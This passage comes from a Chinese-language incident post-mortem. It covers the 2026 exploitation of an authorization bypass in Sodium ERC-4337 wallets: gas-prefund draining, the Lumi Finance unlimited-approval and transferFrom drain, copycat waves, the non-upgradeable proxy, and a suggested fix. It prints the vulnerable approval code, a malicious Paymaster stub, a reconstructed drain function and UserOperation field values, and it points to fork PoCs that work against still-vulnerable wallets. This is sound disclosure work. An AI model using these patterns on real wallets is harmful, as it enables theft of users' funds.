6. `checkValidSodiumSignature` 得到签名有效的结果，且 `signer == sessionKey`；在 `_authProof` 尚未验证时，`_validateSignature` 便返回 `validationData == 0`，表示账户验证成功。
7. 验证阶段支付 prefund。EntryPoint 把 `actualGasCost` 打给合约 B。
8. `callGasLimit = 0` 时，业务执行失败，真正的 `_authProof` 检查没有机会完成。
9. 循环结束后，B `SELFDESTRUCT`，把累积的 ETH 转给攻击者 EOA `0x7bD736631Afbe1d3795a94F60574f7fA0aE89347`。

次日的代币路径复用同一处验证绕过，但 UserOperation 字段不同：`paymasterAndData` 指向恶意 Paymaster，验证阶段触发 `_approvePaymasterToken`，再在独立交易中 `transferFrom`。那条路径见 5.2，不属于 7 月 12 日这笔主交易。


#### 5.1.8 攻击规模与经济结果

主攻击交易不是外层一次性提交 `ops[300]`，而是由合约 B 在同一笔交易内连续发起 300 次 `handleOps([userOp], beneficiary=B)`。全部 300 条 `UserOperationEvent` 均为 `success = false`，但 `actualGasCost` 总和为 **11.761122296529424 ETH**，与公开情报中的 11.76 ETH 精确吻合。合约 B 字节码中硬编码的 300 个目标地址见 [`data/victims_300_from_bytecode.txt`](data/victims_300_from_bytecode.txt)。

攻击者随后连续使用“CREATE 一次性合约 → 抽取 → 自毁”的模式。随着受害钱包在 EntryPoint 中的押金耗尽，后续单笔收益递减为 2.51、1.50、0.87、0.49、0.29 ETH等。首笔交易约 2.4 秒后，跟风地址开始复制同类字节码。7 月 12 日共发生 28 笔批量攻击交易，涉及 8 个攻击者 EOA，合计抽出 **17.75 ETH**。

对全部 8,837 个 Sodium 历史钱包的 `implementation` slot 扫描显示，链上存在两份几乎完全相同的 `Sodium.sol` 实现字节码，仅有编译器 codegen 差异，签名校验逻辑一致，且部署区块范围大量重叠。这 300 个目标中有 3 个绑定另一份实现，同样扣款成功，证明两份实现均可利用，而非“漏洞版与修复版”。

### 5.2 2026-07-13 Lumi Finance 无限授权搬空

次日，同一个钱包授权绕过漏洞被用来搬代币，而不是抽 gas。整次攻击分成两步对应两笔独立交易：第一步调用公开的 `EntryPoint.handleOps`，在验证阶段给恶意合约写下无限 `approve`；第二步另发一笔普通交易，用标准 ERC-20 `transferFrom` 把余额转走。授权交易是 [`0x630654fb...4c6604`](https://arbiscan.io/tx/0x630654fb1c8914405cf81bb02f091b049f19403a152f624f7b8a00c7724c6604)，由 EOA `0xce1a3bb0b98d0d90c7dd0620ab86c9a771888d88` 发起；搬空交易是 [`0x1cdba4c3...c2b9f0`](https://arbitrum.blockscout.com/tx/0x1cdba4c3f9c925e6d03ce8d07965a7521ee4e7258f6c5eeae8a7998886c2b9f0)。

恶意合约 [`0x56362412...8e8a1`](https://arbiscan.io/address/0x56362412ae17cac443aafbab4289946ad958e8a1) 在两步里都要用，同时充当四个身份：恒返回有效值的 ERC-1271 签名人、被提议的 `sessionKey`、`paymasterAndData` 里自称的 Paymaster，以及第二步调用 `transferFrom` 的搬钱人。

与 5.1 不同，这一步不依赖钱包里的原生 ETH 或 EntryPoint deposit。`paymasterAndData` 一旦指向恶意合约，EntryPoint 就按 Paymaster 代付处理，传给 `validateUserOp` 的 `missingAccountFunds` 为 `0`。目标仍须是 Sodium 钱包、nonce 填对、`isSafe` 能过，并且钱包里确有可被授权的代币。

![授权搬空](picture/5.2.png)


#### 5.2.1 第一步：验证阶段落地无限授权

第一步目标不是把代币转走，而是让受害钱包对恶意合约留下一笔额度等于 `type(uint256).max` 的 ERC-20 授权。这笔授权写在 `validateUserOp` 里，业务执行随后失败，但已经写下的 `approve` 不会被撤销。

![第一步](picture/5.2.1.png)

恶意合约方法 `0x363e464b` 为每个目标读取正确 nonce，构造未经钱包授权的 `UserOperation`，再直接调用 `EntryPoint.handleOps`。代表性字段如下：

| 字段 | 该路径的实际取值 |
|---|---|
| `sender` | 受害 Sodium Proxy |
| `callData` | `executeWithSodiumAuthSession`；`AddSession.sessionKey = 0x56362412...8e8a1`；`_authProof = 0x`；`Transaction[] = []` |
| `callGasLimit` | `0` |
| `verificationGasLimit` | `800,000`（需覆盖签名校验与随后的 `approve`） |
| `paymasterAndData` | 恶意合约地址 + `0x095ea7b3` + USDT0 地址，共 44 字节 |
| `signature` | 类型 `0x01`、`signer` 为同一恶意合约 |

`paymasterAndData` 的布局是：前 20 字节自称 Paymaster，中间 4 字节为 `approve(address,uint256)` 的选择器 `0x095ea7b3`，后 20 字节为被授权代币。攻击者让 `signer == AddSession.sessionKey == Paymaster ==` 同一合约，并把 `callGasLimit` 设为 `0`。

签名绕过与 5.1.4 相同：`checkValidSodiumSignature` 读取攻击者填写的 `signer`，恶意合约恒返回 ERC-1271 magic value，`_validateSignature` 再确认 `sessionKey == signer` 且默认 `isSafe == true`，于是返回 `validationData == 0`。`_authProof` 此时仍未验证。

与 5.1 的分叉发生在验证阶段末尾。`validateUserOp` 在签名校验之后无条件调用 `_approvePaymasterToken`。Sodium 还定义了一份自己的 `IERC20Paymaster` 接口，用来向自称的 Paymaster 询问“最少要批多少、建议批多少”；真正的 ERC-20 `approve` 就按这个返回值去写：

```solidity
function _approvePaymasterToken(UserOperation calldata userOp) private {
    bytes calldata paymasterAndData = userOp.paymasterAndData;
    if (paymasterAndData.length != 20 + 4 + 20) {
        return;
    } else if (bytes4(paymasterAndData[20:24]) == bytes4(0x095ea7b3)) {
        IERC20Paymaster paymaster = IERC20Paymaster(
            address(bytes20(paymasterAndData[:20]))
        );
        IERC20Metadata payToken = IERC20Metadata(
            address(bytes20(paymasterAndData[24:]))
        );
        (uint256 miniAllowance, uint256 suggestApproveValue) = paymaster
            .getTokenAllowanceCast(payToken);
        if (
            payToken.allowance(address(this), address(paymaster)) <
            miniAllowance
        ) {
            payToken.approve(address(paymaster), suggestApproveValue);
        }
    }
}
```

`paymasterAndData` 中的地址完全由调用方填写，没有白名单或独立签名校验。代码只检查长度和选择器是否为 `approve(address,uint256)`，随后把恶意地址当成可信 Paymaster，询问它应批准多少额度，并原样调用 `approve`。恶意 Paymaster 不需要复杂逻辑：

```solidity
function getTokenAllowanceCast(IERC20Metadata)
    external
    pure
    returns (uint256 miniAllowance, uint256 suggestApproveValue)
{
    return (1, type(uint256).max);
}
```

`miniAllowance = 1` 使授权判断恒成立，`suggestApproveValue = type(uint256).max` 把额度拉满。EntryPoint 随后还会对 `paymasterAndData[:20]` 调用 `validatePaymasterUserOp`；恶意合约同样返回验证通过。账户与 Paymaster 两份 `validationData` 均解析为 `aggregator = address(0)`，因此 5.1.4 所述的 `AA24` 回滚阀门不会触发，验证阶段已经写入的 `approve` 被保留。

这一步里，“最终执行”仍须分成两个阶段看：

**账户验证阶段已经发生的事：**

- `_validateSignature` 返回 `0`；
- `_approvePaymasterToken` 对攻击者指定的代币执行 `approve(恶意合约, type(uint256).max)`；
- EntryPoint 把恶意合约当作 Paymaster 验证通过。

**业务执行阶段试图发生的事：**

- EntryPoint 按 `callData` 调用 `executeWithSodiumAuthSession`；
- `callGasLimit = 0` 时该调用立即失败，真正的 `_authProof` 检查没有机会完成。

因此第一步 UserOperation 的业务执行失败，并不撤销已经落地的无限授权。代币这时还在受害钱包里；攻击者拿到的是以后随时可以动用的额度。


#### 5.2.2 第二步：独立交易 transferFrom 搬空

第二步不再经过 Sodium 或 EntryPoint。攻击者另发一笔普通交易，调用恶意合约方法 `0x96e676e5`，对第一步已经拿到无限授权的钱包执行标准 ERC-20 `transferFrom`，把余额转走。链上合约未开源，该方法的逻辑等价于：

![第二步](picture/5.2.2.png)

```solidity
function drainAllFrom(IERC20Metadata token, address owner, address to) external {
    uint256 balance = token.balanceOf(owner);
    require(token.transferFrom(owner, to, balance), "transferFrom failed");
}
```

代币合约只检查 `allowance` 是否足够。第一步已经把额度写成 `uint256` 最大值，因此这一步不再需要伪造签名、构造 UserOperation，或再次进入钱包验证逻辑。

约 73 分钟窗口内，攻击者通过 **5 份与主恶意合约字节码完全相同的克隆合约**，累计获得 **3,751 个**不同 Sodium 钱包的 USDT0 无限授权，远高于公开报道中“208 个实际被搬空”的数量。其余钱包当时没有值钱代币，但授权持续有效，直至用户撤销或官方修复。5 份克隆中 4 份由 Lumi 主攻击者批量部署，1 份由跟风者复制。

两次重点事件用的是同一个钱包授权绕过漏洞，只是验证阶段的资产出口不同：7 月 12 日走标准 gas 预付，7 月 13 日走 Sodium 自定义的 Paymaster 授权。gas 路径会随余额耗尽而自然衰减；无限授权不会，这是 5.4 仍须单独跟踪 ERC-20 风险的原因。同类 Paymaster 授权路径的本地 fork 测试见 [`poc/test/Sodium0713PaymasterApproveDrainFork.t.sol`](poc/test/Sodium0713PaymasterApproveDrainFork.t.sol)：它针对攻击后仍绑定漏洞实现、仍持有 LUA 的存量钱包，证明这条路径在较新快照上仍可走通，不是对 7 月 13 日原交易的逐字节重放。

### 5.3 一个月的跟风攻击

![一个月的攻击](picture/5.3.png)

攻击字节码公开后，其他地址可以复制相同模式，继续攻击尚未处理的漏洞钱包。随后一个月的批量活动如下：


| 日期               | 批量交易数 | 攻击者数（EOA） | 涉及 UserOp | 提取 ETH  | 备注                              |
| ---------------- | ----- | --------- | --------- | ------- | ------------------------------- |
| 2026-07-12       | 28    | 8         | 6,773     | 17.75   | 原始攻击日                           |
| 2026-07-13       | 274   | 10        | 18,411    | 0.36    | Lumi Finance 无限授权当天，叠加大量 gas 扫尾 |
| 2026-07-14       | 5     | 3         | 349       | 0.005   | 尾声                              |
| 2026-07-15～08-02 | 0     | 0         | 0         | 0       | 18 天无批量活动                       |
| 2026-08-03       | 3     | 1         | 714       | 0.0044  | 18 天空窗后，新地址重新出手                 |
| 2026-08-05       | 1     | 1         | 21        | 0.00007 | 又一个新地址                          |
| 2026-08-06       | 1     | 1         | 250       | 0.0006  | gas 抽取与 250 个钱包 USDT0 无限授权组合攻击  |


2026 年 8 月 10 日对 8 月 6 日后的约 140 万个区块进行增量复查，未发现新的批量 UserOp 活动或 USDT0 无限授权。这并不代表威胁消失，而是 ETH 路径的经济动机已接近枯竭。

### 5.4 经济结局

gas / ETH 这条路径到 8 月已经枯竭。2026 年 8 月 10 日扫描全部 8,837 个钱包，原生 ETH 与 EntryPoint deposit 合计只剩约 **0.00435 ETH**。可偷的余额集中在 7 月 12 日被拿走：当天共抽出 17.75 ETH；5.3 中那些随后复制同一手法的地址，只能在越来越少的残值上动手。到 8 月 10 日，这条路径还能从受害者钱包里抽走的 ETH 只剩这一点，再发一轮批量洗劫也赚不到有意义的钱。

gas/ETH 与 ERC-20 授权的风险性质不同：


| 维度            | gas / 原生 ETH 路径       | ERC-20 无限授权路径                   |
| ------------- | --------------------- | ------------------------------- |
| 是否自然衰减        | 会，余额耗尽后动机消失           | 不会，持续到用户撤销或官方修复                 |
| 2026-08-10 状态 | 全网约剩 0.004 ETH，基本无利可图 | 约 3,100 个钱包仍有未撤销 USDT0 无限授权（7 月 13 日约 2,872 个 + 8 月 6 日新增 250 个，去重后无重叠） |
| 后续关注度         | 较低                    | 仍需关注，钱包收到代币后可随时被 `transferFrom` |


真正未随时间衰减的风险，不是 ETH，而是 7 月 13 日和 8 月 6 日留下的数千笔无限授权。

## 6. 为什么漏洞至今没有被修复

对全部 8,837 个历史 Sodium 钱包的存储槽逐一读取后可以确认，Sodium 的代理并非标准 EIP-1967 代理：标准 implementation slot 为零，它使用**钱包自身地址**作为存储 `implementation` 的 slot key。

```bash
cast storage <wallet> <wallet> --rpc-url https://arb1.arbitrum.io/rpc
# => 0x000000000000000000000000b5bc46df04dee31d219e7664122e29eed9506b8b
```

setter 发现该 slot 非零后会 `revert("Implementation already set")`。这是一次性初始化，而不是可升级代理。每个 Sodium 钱包从部署时起就永久绑定一份 `Sodium.sol` 实现，官方没有批量升级存量钱包的合约能力；可行补救只能是用户迁移资产到新钱包地址。

代理源码显示该结论并非基于命名推断：实现地址以 `address(this)` 作为 storage slot 写入，且仅允许从零地址设置一次；fallback 之后始终委托给该固定实现。


```solidity
function setImpl(address _implementation) external {
    require(_implementation != address(0), "Invalid implementation address");
    address oldImplementation;
    assembly {
        oldImplementation := sload(address())
    }
    require(oldImplementation == address(0), "Implementation already set");
    assembly {
        sstore(address(), _implementation)
    }
}
```

截至 2026 年 8 月 7 日，即攻击发生 26 天后，三项可能随修复变化的旁路组件均未改变：标准 EIP-1967 `OpValidator` 代理实现未变，`SodiumAuth` 实现未变，Factory 字节码未变。Factory 在攻击后没有新的钱包部署事件，官方 SDK（`@0xsodium/` 系列 npm 包）也没有发布新版本。

在攻击后的最新区块 `492946771`（距攻击 29 天）上，Foundry fork 对真实存量钱包 [`0x5929BbfE76d4cf28A99D414b5d69B064902Eda61`](https://arbiscan.io/address/0x5929BbfE76d4cf28A99D414b5d69B064902Eda61)（不在 7 月 12 日主交易的 300 个目标中）进行了动态复现。测试见 [`poc/test/SodiumLatestSnapshotTakeover.t.sol`](poc/test/SodiumLatestSnapshotTakeover.t.sol)。使用攻击者控制且恒返回 magic value 的 ERC-1271 signer，并令 `sessionKey == signer` 后，`validateUserOp` 仍返回 `0`，`handleOps` 仍能把预付 gas 结算给攻击者指定的 `beneficiary`，4 个测试用例全部通过。

静态字节码、组件状态和 fork PoC 的证据相互印证：**漏洞代码没有被修复，只是首轮攻击已抽干最易获取的资金。**


## 7. 反思

ERC-4337 的“验证阶段先确认、后清算”是否天然不安全？答案是否定的：协议保护 Bundler 的经济激励本身合理，问题在于它把“信任如何建立”完全交由钱包实现，却没有为验证阶段可能产生的资产影响提供统一安全护栏。

本案中，同一钱包授权绕过漏洞先后撬动了协议标准要求的 gas 预付和项目额外加入的 Paymaster 授权。攻击者提供的 ERC-1271 签名在标准语义下确实有效；漏洞在于钱包授权有效性尚未成立时，`_validateSignature` 仍返回 `validationData == 0`（账户验证成功）。因此，这两类验证阶段副作用都被 EntryPoint 接受，也不会因后续业务执行失败而自动消失。

最小修复应首先消除验证阶段中不必要的授权副作用，并让会话 proof 在返回 `validationData == 0`（账户验证成功）之前完成校验。以下示例表达这一安全边界；生产实现还应使用严格的 calldata 解码、有效期检查与针对异常 proof 的明确 revert 策略。


```solidity
function validateUserOp(
    UserOperation calldata userOp,
    bytes32 userOpHash,
    uint256 missingAccountFunds
) external returns (uint256) {
    _requireFromEntryPoint();
    uint256 validationData = _validateSignatureAndSessionProof(userOp, userOpHash);
    if (validationData != 0) return validationData;

    _validateNonce(userOp.nonce);
    _payPrefund(missingAccountFunds);
    // 不在验证阶段根据任意 userOp.paymasterAndData 写入 ERC-20 allowance。
    return 0;
}
```

由此得到三点反思：

- **验证阶段应遵循最小特权。** 授权、转账和持久状态写入不应无条件放在 `validateUserOp` 中，尤其不能发生在钱包授权有效性尚未由可信凭证确认之前。标准要求的签名、nonce、gas 预付已是“必要之恶”，`_approvePaymasterToken` 则进一步扩大了风险边界。
- **应专门审计“自证式”校验。** 若安全判断中的变量都来自同一个不可信输入源，那么变量之间再自洽也不能证明真实授权。至少一个决定性条件必须来自攻击者无法伪造的外部凭证。
- **一次性初始化代理是双刃剑。** 它降低了升级权限被劫持导致批量沦陷的风险，但也使官方在漏洞发生后失去批量止损能力。本案中，全部 8,837 个已部署的 Sodium 代理都绑定在两份漏洞实现之一上，官方无法批量升级，用户只能自行迁移。



## 附录：关键链上/代码索引

本附录分三部分：链上地址与交易、官方链下材料，以及本文同目录下实际用到的本地附件。本地路径均相对本文件所在的 `sodium-erc4337-验证阶段授权绕过全景复盘/` 目录。

### 链上地址与交易

- `Sodium.sol`（主漏洞实现，8,626 个钱包）：[0xb5bc46df04dee31d219e7664122e29eed9506b8b](https://arbiscan.io/address/0xb5bc46df04dee31d219e7664122e29eed9506b8b)
- 第二份漏洞实现（同一源码另一次编译，211 个钱包）：[0x46516e846ccba95fefc8da6a3cbab875367e5c46](https://arbiscan.io/address/0x46516e846ccba95fefc8da6a3cbab875367e5c46)
- `SodiumAuth`（MPC 授权证明核验）：[0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6](https://arbiscan.io/address/0x8987ECEa30337FD2ebC5A07Da0cc6EFFCc051BE6)
- Sodium Factory：[0x5Eb4bcAEB78a7a765FA3F7285eE6B3E08CCB2c09](https://arbiscan.io/address/0x5Eb4bcAEB78a7a765FA3F7285eE6B3E08CCB2c09)（[2023-10-21 部署交易](https://arbiscan.io/tx/0x7e95890c84518dea5aa0f9eb505e3f7d77b73e0e8222e65675af80b25e428de0)）
- 产品登录页：[wallet.sodiums.org](https://wallet.sodiums.org/)
- ERC-4337 EntryPoint（v0.6）：[0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789](https://arbiscan.io/address/0x5FF137D4b0FDCD49DcA30c7CF57E578a026d2789)
- 7 月 12 日主攻击交易：[0x738995176c3bbd22f8deabd7a1e6b89a044231781b39aa2f350897535e6d7bc1](https://arbiscan.io/tx/0x738995176c3bbd22f8deabd7a1e6b89a044231781b39aa2f350897535e6d7bc1)
- 7 月 13 日 Lumi Finance 授权交易：[0x630654fb1c8914405cf81bb02f091b049f19403a152f624f7b8a00c7724c6604](https://arbiscan.io/tx/0x630654fb1c8914405cf81bb02f091b049f19403a152f624f7b8a00c7724c6604)
- 7 月 13 日 Lumi Finance 搬空交易：[0x1cdba4c3f9c925e6d03ce8d07965a7521ee4e7258f6c5eeae8a7998886c2b9f0](https://arbitrum.blockscout.com/tx/0x1cdba4c3f9c925e6d03ce8d07965a7521ee4e7258f6c5eeae8a7998886c2b9f0)

### 官方链下材料

- [Key Management 文档](https://sodiums.gitbook.io/sodium-documentation/overview/key-management)（GitBook，访问于 2026-08-25）
- [MPC Wallets: Revolutionizing Digital Asset Security and User Experience](https://medium.com/@sodiums_org/mpc-wallets-revolutionizing-digital-asset-security-and-user-experience-85359986bcfb)（Sodium Wallet 官方 Medium，2023-07-17）

两者均非正式白皮书，不作为链上行为的证据。

### 本地附件

- Sodium 钱包开源源码：[`sodium/`](sodium/)（入口 [`sodium/contracts/Sodium.sol`](sodium/contracts/Sodium.sol)）
- 链上未开源实现的反编译：[`sodium/decompiled/`](sodium/decompiled/)（`SodiumAuth.verifyProof`、`UserOperationValidator.validateUserOp`）
- 对照 AA 钱包的链上核验源码：[`aa-wallets/`](aa-wallets/)（溯源清单 [`aa-wallets/MANIFEST.md`](aa-wallets/MANIFEST.md)）
- 对照分析：[会话密钥新增授权的正确实现：Biconomy、ZeroDev Kernel、Modular Account v1、v2 与 Nexus + SmartSession 链上代码核验](aa-wallets/aa_wallets_session_key_correct_implementations.md)
- 可运行 Foundry 工程：[`poc/`](poc/)（[`foundry.toml`](poc/foundry.toml)、[`remappings.txt`](poc/remappings.txt)）
- 第 4 章 gas 预付 fork PoC：[`poc/test/SodiumPrefundDrain.t.sol`](poc/test/SodiumPrefundDrain.t.sol)；辅助合约 [`poc/src/PoCHelpers.sol`](poc/src/PoCHelpers.sol)
- 第 5.2 节 Paymaster 授权路径的现状 fork PoC：[`poc/test/Sodium0713PaymasterApproveDrainFork.t.sol`](poc/test/Sodium0713PaymasterApproveDrainFork.t.sol)
- 第 6 章攻击后最新快照 fork PoC：[`poc/test/SodiumLatestSnapshotTakeover.t.sol`](poc/test/SodiumLatestSnapshotTakeover.t.sol)
- 7 月 12 日主交易 300 个目标地址：[`data/victims_300_from_bytecode.txt`](data/victims_300_from_bytecode.txt)
- 文中插图：[`picture/`](picture/)


